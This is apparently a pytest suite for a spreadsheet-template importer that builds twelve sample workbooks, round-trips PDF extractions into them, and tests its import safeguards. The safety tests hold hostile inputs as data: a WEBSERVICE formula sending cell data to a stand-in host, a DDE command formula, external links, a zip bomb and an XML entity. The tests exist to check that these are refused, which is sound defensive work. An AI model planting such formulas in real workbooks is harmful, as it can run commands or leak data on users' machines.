"""RUN T16, phase 4: twelve client-style workbooks become templates, and the
download of a document read with one looks like the client's file.

Each workbook is built here. The PDF is drawn from the same values, a stub
answers for the model by quoting the page, and the written workbook is opened
and read back."""
from __future__ import annotations

import copy
import datetime as dt
import importlib.util
import io
import json
import re
import zipfile
from types import SimpleNamespace

import openpyxl
import pytest
from openpyxl.styles import Alignment, Border, Font, PatternFill, Side
from openpyxl.worksheet.table import Table, TableStyleInfo

from tests.harness import bootstrap as bs

bs.bootstrap()

import extractor  # noqa: E402
from app.services.excel_template import write_template_workbook  # noqa: E402
from app.services.template_import import ImportRefused, import_file, safe_formula  # noqa: E402
from app.services.template_parsing import _parse_template  # noqa: E402

BOLD = Font(bold=True)
GREY = PatternFill("solid", fgColor="FFD9D9D9")
THIN = Side(style="thin")
BOX = Border(left=THIN, right=THIN, top=THIN, bottom=THIN)


def _new(rows=(), bold=(), title="Data"):
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = title
    for r in rows:
        ws.append(list(r))
    for r in bold:
        for c in ws[r]:
            if c.value is not None:
                c.font, c.fill = BOLD, GREY
    return wb, ws


# -- the twelve workbooks ------------------------------------------------------
def header_only():
    return _new([["Date", "Description", "Amount"]], [1])[0]


def header_and_examples():
    wb, ws = _new([["Date", "Payee", "Amount"], [dt.date(2025, 1, 2), "Sample Co", 10.5],
                   [dt.date(2025, 1, 3), "Other Co", 20]], [1])
    for r in (2, 3):
        ws.cell(r, 1).number_format = "dd/mm/yyyy"
        ws.cell(r, 3).number_format = "#,##0.00"
    ws.column_dimensions["B"].width = 33
    return wb


def excel_table():
    wb, ws = _new([["Item", "Qty", "Price", "Line total"], ["Sample", 1, 2.0, "=B2*C2"]])
    t = Table(displayName="Lines", ref="A1:D2")
    t.tableStyleInfo = TableStyleInfo(name="TableStyleMedium2", showRowStripes=True)
    ws.add_table(t)
    return wb


def spacer_columns():
    return _new([["Date", None, "Description", None, "Amount"]], [1])[0]


def side_by_side():
    wb, ws = _new([["Earnings", "Amount", None, None, "Deductions", "Taken"],
                   ["Sample pay", 1, None, None, "Sample tax", 2]], [1])
    return wb


def stacked():
    return _new([["Income", None], ["Source", "Amount"], ["Example", 1], [], ["Costs", None],
                 ["Supplier", "Cost"], ["Example", 2]], [2, 6])[0]


def key_value():
    wb, ws = _new([["Vendor", None], ["Invoice No", None], ["Invoice Date", None], ["Total Due", None]])
    for r in range(1, 5):
        ws.cell(r, 1).font = BOLD
        ws.cell(r, 2).border = BOX
    ws.cell(4, 2).number_format = "#,##0.00"
    return wb


def merged_headers():
    wb, ws = _new([["Quarterly report", None, None], ["Account", "Debit", "Credit"], ["x", 1, 2]], [1, 2])
    ws.merge_cells("A1:C1")
    ws["A1"].alignment = Alignment(horizontal="center")
    return wb


def totals_row():
    wb, ws = _new([["Item", "Amount"], ["Example A", 5], ["Example B", 6], ["Total", "=SUM(B2:B3)"]], [1, 4])
    return wb


def several_sheets():
    wb, ws = _new([["Invoice No", None], ["Total Due", None]], title="Summary")
    for r in (1, 2):
        ws.cell(r, 1).font = BOLD
    ws["A3"], ws["B3"] = "Check", "=SUM(Lines!B2:B3)"
    w2 = wb.create_sheet("Lines")
    for r in (["Item", "Amount"], ["Example", 1], ["Example 2", 1]):
        w2.append(r)
    for c in w2[1]:
        c.font, c.fill = BOLD, GREY
    return wb


def formulas():
    wb, ws = _new([["Item", "Qty", "Rate", "Cost"], ["e", 1, 2, "=B2*C2"], ["f", 1, 2, "=B3*C3"],
                   [None, None, "Net", "=SUM(D2:D3)"], [None, None, "VAT", "=ROUND(D4*0.2,2)"]], [1])
    return wb


def hidden_and_odd():
    wb, ws = _new([["Ref", "Secret", "Paid on", "Share", "Amount"], ["r1", "z", dt.date(2025, 2, 1), 0.5, 9]], [1])
    for c, f in ((3, "d mmm yyyy"), (4, "0.0%"), (5, '[$€-2] #,##0.00;(#,##0.00)')):
        ws.cell(2, c).number_format = f
    ws.column_dimensions["B"].hidden = True
    ws.freeze_panes = "A2"
    return wb


#: name -> (workbook, [table columns in order], [field labels], example cells, formulas)
BOOKS = {
    "header_only": (header_only, [["Date", "Description", "Amount"]], [], 0, 0),
    "header_and_examples": (header_and_examples, [["Date", "Payee", "Amount"]], [], 6, 0),
    "excel_table": (excel_table, [["Item", "Qty", "Price"]], [], 3, 1),
    "spacer_columns": (spacer_columns, [["Date", "Description", "Amount"]], [], 0, 0),
    "side_by_side": (side_by_side, [["Earnings", "Amount"], ["Deductions", "Taken"]], [], 4, 0),
    "stacked": (stacked, [["Source", "Amount"], ["Supplier", "Cost"]], [], 4, 0),
    "key_value": (key_value, [], ["Vendor", "Invoice No", "Invoice Date", "Total Due"], 0, 0),
    "merged_headers": (merged_headers, [["Account", "Debit", "Credit"]], [], 3, 0),
    "totals_row": (totals_row, [["Item", "Amount"]], [], 4, 1),
    "several_sheets": (several_sheets, [["Item", "Amount"]], ["Invoice No", "Total Due"], 4, 1),
    "formulas": (formulas, [["Item", "Qty", "Rate"]], [], 6, 3),
    "hidden_and_odd": (hidden_and_odd, [["Ref", "Paid on", "Share", "Amount"]], [], 4, 0),
}


def _bytes(wb):
    b = io.BytesIO()
    wb.save(b)
    return b.getvalue()


def _sheets(grid):
    return grid["sheets"] if "sheets" in grid else [grid]


@pytest.mark.parametrize("name", BOOKS)
def test_each_workbook_is_understood_without_edits(name):
    make, tables, fields, examples, forms = BOOKS[name]
    out = import_file(name + ".xlsx", _bytes(make()))
    td = _parse_template(SimpleNamespace(description=json.dumps(out["grid"]), document_type="other",
                                         name=name, columns_json=None))
    shape = td["shape"]
    assert [[c["header"] for c in b["columns"]] for b in shape["repeat_bands"]] == tables
    assert [f["row_label"] for f in shape["field_slots"]] == fields
    assert sum(len(g.get("examples") or {}) for g in _sheets(out["grid"])) == examples
    assert sum(len(g.get("formulas") or {}) for g in _sheets(out["grid"])) == forms
    for g in _sheets(out["grid"]):
        for k in g.get("examples") or {}:
            assert not (g["cells"].get(k) or {}).get("value"), "an example is never fixed text"
    said = " ".join(f["text"] for f in out["findings"])
    for t in tables:
        assert "Table with columns " + ", ".join(t) in said
    assert not re.search(r"\b(?:slot|band|region|orientation)\b", said + " ".join(out["warnings"]), re.I)


# -- round trips ---------------------------------------------------------------
def _pdf(path, pages):
    """One page of `[(x, y, text)]` per entry."""
    spec = importlib.util.spec_from_file_location("make_scan_variants",
                                                  bs.TESTS_DIR / "fixtures" / "make_scan_variants.py")
    gen = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(gen)
    path.write_bytes(gen.build_pdf([{"w_pt": 612.0, "h_pt": 792.0, "ops": gen._text_ops(
        [(x, 792 - y, 10, t) for x, y, t in items], 0)} for items in pages]))


_SLOT = re.compile(r'^\s+(F\d+): .*labelled "(.+)"\s*$', re.M)


def _read(tmp_path, grid, fields, tables):
    """`tables`: {tuple(columns): rows}. The record read from a PDF printing them."""
    items, y, lines = [], 60, []
    for k, v in fields.items():
        items += [(60, y, k), (220, y, v)]
        y += 18
    for cols, rows in tables.items():
        y += 14
        for row in [cols, *rows]:
            items += [(60 + 120 * i, y, t) for i, t in enumerate(row)]
            y += 18
    pdf = tmp_path / "doc.pdf"
    _pdf(pdf, [items])

    def extract(**kw):
        prompt = kw.get("prompt") or ""
        out = {"fields": {}, "tables": {}}
        for sid, label in _SLOT.findall(prompt):
            v = fields.get(re.sub(r'".*', "", label))
            if v:
                out["fields"][sid] = {"value": v, "source": f"{label} {v}", "page": 1}
        for name, body in re.findall(r'TABLE "([^"]+)"(.*?)(?=TABLE "|\Z)', prompt, re.S):
            for cols, rows in tables.items():
                if all(c in body.split("\n\n")[0] for c in cols) and name not in out["tables"]:
                    out["tables"][name] = [{**dict(zip(cols, r)), "source": " ".join(r), "page": 1} for r in rows]
        return SimpleNamespace(success=True, parsed_json=out, raw_text=json.dumps(out), tokens_used=0,
                               model_used="stub", error="")
    td = _parse_template(SimpleNamespace(description=json.dumps(grid), document_type="other", name="t", columns_json=None))
    (r,) = extractor.run_extraction(SimpleNamespace(llm=SimpleNamespace(extract=extract)), str(pdf), copy.deepcopy(td))
    assert r.success, r.error
    return SimpleNamespace(filename="doc.pdf", original_filename="doc.pdf", get_extracted_data=lambda: r.extracted_data)


def _write(docs, grid):
    wb = openpyxl.Workbook()
    notes = write_template_workbook(wb, wb.active, docs, grid, openpyxl, provenance=True, audit=False)
    return openpyxl.load_workbook(io.BytesIO(_bytes(wb))), notes


def _cells(ws):
    return [[c.value for c in row] for row in ws.iter_rows()]


def test_round_trip_header_and_examples(tmp_path):
    g = import_file("a.xlsx", _bytes(header_and_examples()))["grid"]
    doc = _read(tmp_path, g, {}, {("Date", "Payee", "Amount"): [
        ("2026-03-14", "Alder Ltd", "1,250.00"), ("2026-03-15", "Birch Ltd", "80.25"), ("2026-03-28", "Cedar Ltd", "7.00")]})
    wb, _n = _write([doc], g)
    ws = wb["Data"]
    assert [c.value for c in ws[1]][:3] == ["Date", "Payee", "Amount"] and ws["A1"].font.b
    assert "Sample Co" not in json.dumps(_cells(ws), default=str)
    assert [ws.cell(r, 2).value for r in (2, 3, 4)] == ["Alder Ltd", "Birch Ltd", "Cedar Ltd"]
    assert ws["C2"].value == 1250 and ws["C2"].number_format == ws["C4"].number_format == "#,##0.00"
    assert ws["A2"].value == dt.datetime(2026, 3, 14) and ws["A2"].number_format == "dd/mm/yyyy"
    assert round(ws.column_dimensions["B"].width) == 33 and ws.max_row == 4


def test_round_trip_formulas_follow_the_rows(tmp_path):
    g = import_file("a.xlsx", _bytes(formulas()))["grid"]
    rows = [("Oak", "2", "3.50"), ("Elm", "1", "9.00"), ("Fir", "4", "2.25"), ("Yew", "6", "1.10")]
    wb, _n = _write([_read(tmp_path, g, {}, {("Item", "Qty", "Rate"): rows})], g)
    ws = wb["Data"]
    assert [ws.cell(r, 4).value for r in range(2, 6)] == [f"=B{r}*C{r}" for r in range(2, 6)]
    assert (ws["C6"].value, ws["D6"].value, ws["D7"].value) == ("Net", "=SUM(D2:D5)", "=ROUND(D6*0.2,2)")


def test_round_trip_totals_row_with_fewer_rows_than_the_example(tmp_path):
    g = import_file("a.xlsx", _bytes(totals_row()))["grid"]
    wb, _n = _write([_read(tmp_path, g, {}, {("Item", "Amount"): [("Only one", "44.10")]})], g)
    assert _cells(wb["Data"])[1][:2] == ["Only one", 44.1]
    assert _cells(wb["Data"])[2][:2] == ["Total", "=SUM(B2:B2)"]


def test_round_trip_several_sheets(tmp_path):
    g = import_file("a.xlsx", _bytes(several_sheets()))["grid"]
    doc = _read(tmp_path, g, {"Invoice No": "INV-77", "Total Due": "$30.00"},
                {("Item", "Amount"): [("Desk", "10.00"), ("Lamp", "15.00"), ("Pen", "5.00")]})
    wb, _n = _write([doc], g)
    assert wb.sheetnames == ["Summary", "Lines"]
    assert wb["Summary"]["B1"].value == "INV-77" and wb["Summary"]["B2"].value == 30
    assert wb["Summary"]["B3"].value == "=SUM('Lines'!B2:B4)"
    assert [r[:2] for r in _cells(wb["Lines"])] == [["Item", "Amount"], ["Desk", 10], ["Lamp", 15], ["Pen", 5]]


def test_a_cell_left_empty_and_a_refused_table():
    from template_shape import compute_shape
    lab = {"0,0": {"value": "Employee"}, "1,0": {"value": "Date"}}
    assert [f["ref"] for f in compute_shape({"cells": lab, "noFill": ["0,1"]})["field_slots"]] == ["B2"]
    heads = {"0,0": {"value": "Date"}, "0,1": {"value": "Item"}, "0,2": {"value": "Amount"}}
    assert len(compute_shape({"cells": heads})["repeat_bands"]) == 1
    no = [{"r1": 0, "c1": 0, "r2": 5, "c2": 2}]
    assert compute_shape({"cells": heads, "notTables": no})["repeat_bands"] == []


def test_round_trip_key_value_and_hidden_columns(tmp_path):
    g = import_file("a.xlsx", _bytes(key_value()))["grid"]
    doc = _read(tmp_path, g, {"Vendor": "Alder Ltd", "Invoice No": "0042", "Invoice Date": "2026-03-14",
                              "Total Due": "1,999.50"}, {})
    ws = _write([doc], g)[0]["Data"]
    assert [ws.cell(r, 2).value for r in range(1, 5)] == ["Alder Ltd", "0042", dt.datetime(2026, 3, 14), 1999.5]
    assert ws["B4"].number_format == "#,##0.00" and ws["B1"].border.top.style == "thin"
    g = import_file("b.xlsx", _bytes(hidden_and_odd()))["grid"]
    doc = _read(tmp_path, g, {}, {("Ref", "Paid on", "Share", "Amount"): [("R-9", "2026-03-14", "12.5%", "$44.00")]})
    wb, notes = _write([doc], g)
    ws = wb["Data"]
    assert ws.column_dimensions["B"].hidden and ws["B2"].value is None and ws.freeze_panes == "A2"
    assert ws["C2"].number_format == "d mmm yyyy" and ws["D2"].value == 0.125 and ws["D2"].number_format == "0.0%"
    assert ws["E2"].value == 44 and "$" in ws["E2"].number_format and "€" not in ws["E2"].number_format
    assert any("currency" in n for n in notes), "a template in euros never relabels printed dollars"


def test_two_documents_keep_their_own_formulas(tmp_path):
    g = import_file("a.xlsx", _bytes(totals_row()))["grid"]
    a = _read(tmp_path, g, {}, {("Item", "Amount"): [("A1", "1.50"), ("A2", "2.50")]})
    b = _read(tmp_path, g, {}, {("Item", "Amount"): [("B1", "3.50")]})
    ws = _write([a, b], g)[0]["Data"]
    f = [c.value for row in ws.iter_rows() for c in row if str(c.value).startswith("=")]
    top = next(c.row for c in ws["A"] if c.value == "B1")
    assert f == ["=SUM(B2:B3)", f"=SUM(B{top}:B{top})"]


# -- other shapes ----------------------------------------------------------------
def test_a_filled_in_file_becomes_a_short_template():
    wb, ws = _new([["Date", "Payee", "Amount"]], [1])
    for i in range(300):
        ws.append([dt.date(2025, 1, 1), f"Payee {i}", i])
    ws.append(["Total", None, "=SUM(C2:C301)"])
    g = import_file("full.xlsx", _bytes(wb))["grid"]
    # RUN T19: a filled-in file's example row is empty (no `examples` at all)
    assert g["regions"][0]["r2"] < 12 and len(g.get("examples") or {}) < 40
    (k, f), = g["formulas"].items()
    assert f == f"=SUM(C2:C{g['regions'][0]['r2'] + 1})" and k == f"{g['regions'][0]['r2'] + 1},2"


def test_one_question_when_a_gap_is_ambiguous():
    wb, _ws = _new([["Date", "Text", None, "Debit", "Balance"], [dt.date(2025, 1, 1), "x", None, 1, 2]], [1])
    q = import_file("a.xlsx", _bytes(wb))["questions"]
    assert len(q) == 1 and len(q[0]["one"]) == 1 and len(q[0]["two"]) == 2


def test_csv():
    out = import_file("cols.csv", "Date;Payee;Amount\n01/02/2025;Acme;12\n".encode())
    assert [f["text"] for f in out["findings"]][0].startswith("Table with columns Date, Payee, Amount")
    with pytest.raises(ImportRefused):
        import_file("x.csv", b"just one line of text\n")


def test_excel_table_words_in_formulas_become_addresses():
    wb, ws = _new([["Item", "Qty", "Price", "Net"], ["s", 1, 2, "=Lines[[#This Row],[Qty]]*Lines[[#This Row],[Price]]"]])
    ws.add_table(Table(displayName="Lines", ref="A1:D2"))
    ws["F1"] = "=SUM(Lines[Net])"
    f = import_file("a.xlsx", _bytes(wb))["grid"]["formulas"]
    assert f["1,3"] == "=B2*C2" and f["0,5"] == "=SUM(D2:D2)"


# -- safety --------------------------------------------------------------------
def test_formulas_that_reach_out_are_dropped_and_named():
    wb, ws = _new([["Item", "Amount"], ["a", 1]], [1])
    for i, f in enumerate(['=WEBSERVICE("http://x.example/a")', "='[1]Other'!A1", '=HYPERLINK("http://x")',
                           "=cmd|' /C calc'!A0", '=INDIRECT("A1")'], 5):
        ws.cell(i, 1).value = f
    out = import_file("a.xlsx", _bytes(wb))
    assert not out["grid"].get("formulas") and any("left out" in w for w in out["warnings"])
    assert safe_formula("=SUM(A1:A3)") and safe_formula("=VLOOKUP(A1,B1:C9,2,FALSE)")


def test_a_stored_unsafe_formula_is_never_written(tmp_path):
    g = copy.deepcopy(import_file("a.xlsx", _bytes(totals_row()))["grid"])
    k = next(iter(g["formulas"]))
    g["formulas"][k] = '=WEBSERVICE("http://x.example/"&A1)'
    wb, _n = _write([_read(tmp_path, g, {}, {("Item", "Amount"): [("One", "1.50")]})], g)
    assert not any(str(c.value).startswith("=") for row in wb["Data"].iter_rows() for c in row)


@pytest.mark.parametrize("name,data,word", [
    ("a.xls", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1rest", "Save As"),
    ("a.xlsx", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1rest", "password"),
    ("a.xlsx", b"%PDF-1.4", "not an Excel file"), ("a.xlsx", b"PK\x03\x04broken", "damaged"),
    ("a.xlsx", b"", "empty"), ("a.docx", b"PK", "sample document"), ("a.exe", b"MZ", "Excel file"),
    ("a.xlsx", b"PK" + b"0" * (5 * 1024 * 1024), "larger than"), ("a.csv", b"\x00\x01a,b\n", "not a CSV")],
    ids=lambda v: v[:20] if isinstance(v, str) else "data")
def test_a_file_that_is_not_a_template_is_refused_in_plain_words(name, data, word):
    with pytest.raises(ImportRefused) as e:
        import_file(name, data)
    assert word.lower() in str(e.value).lower()


def _zip(**entries):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for k, v in entries.items():
            z.writestr(k.replace("__", "/"), v)
    return b.getvalue()


def test_a_zip_bomb_and_an_entity_are_refused_before_they_are_read():
    for e in ({"xl__workbook.xml": "<a/>", "xl__worksheets__sheet1.xml": b"0" * 70_000_000},
              {"xl__workbook.xml": "<a/>", "xl__big.xml": b"0" * 30_000_000},
              {"xl__workbook.xml": "<!DOCTYPE x [<!ENTITY a 'b'>]><a/>"}, {"other.txt": "x"}):
        with pytest.raises(ImportRefused):
            import_file("a.xlsx", _zip(**e))


def test_too_many_cells_rows_and_columns_are_refused():
    wb, ws = _new([["A", "B"]])
    for i in range(10_100):
        ws.append([1, 2])
    with pytest.raises(ImportRefused, match="filled cells"):
        import_file("a.xlsx", _bytes(wb))
    wb, _ws = _new([[f"H{i}" for i in range(80)]], [1])
    with pytest.raises(ImportRefused, match="columns"):
        import_file("a.xlsx", _bytes(wb))


def test_macros_are_not_read_and_the_screen_says_so():
    data = _bytes(header_only())
    b = io.BytesIO(data)
    with zipfile.ZipFile(b, "a") as z:
        z.writestr("xl/vbaProject.bin", b"macro")
    assert any("macros" in w for w in import_file("a.xlsm", b.getvalue())["warnings"])


def test_an_old_template_is_read_as_before():
    from template_shape import compute_shape
    g = {"cells": {"0,0": {"value": "Invoice No"}, "2,0": {"value": "Item"}, "2,1": {"value": "Amount"},
                   "5,0": {"value": "Total"}}, "merges": {}, "colWidths": [], "repeatRows": []}
    a = compute_shape(copy.deepcopy(g))
    b = compute_shape({**copy.deepcopy(g), "formulas": {}, "noFill": []})
    assert a == b
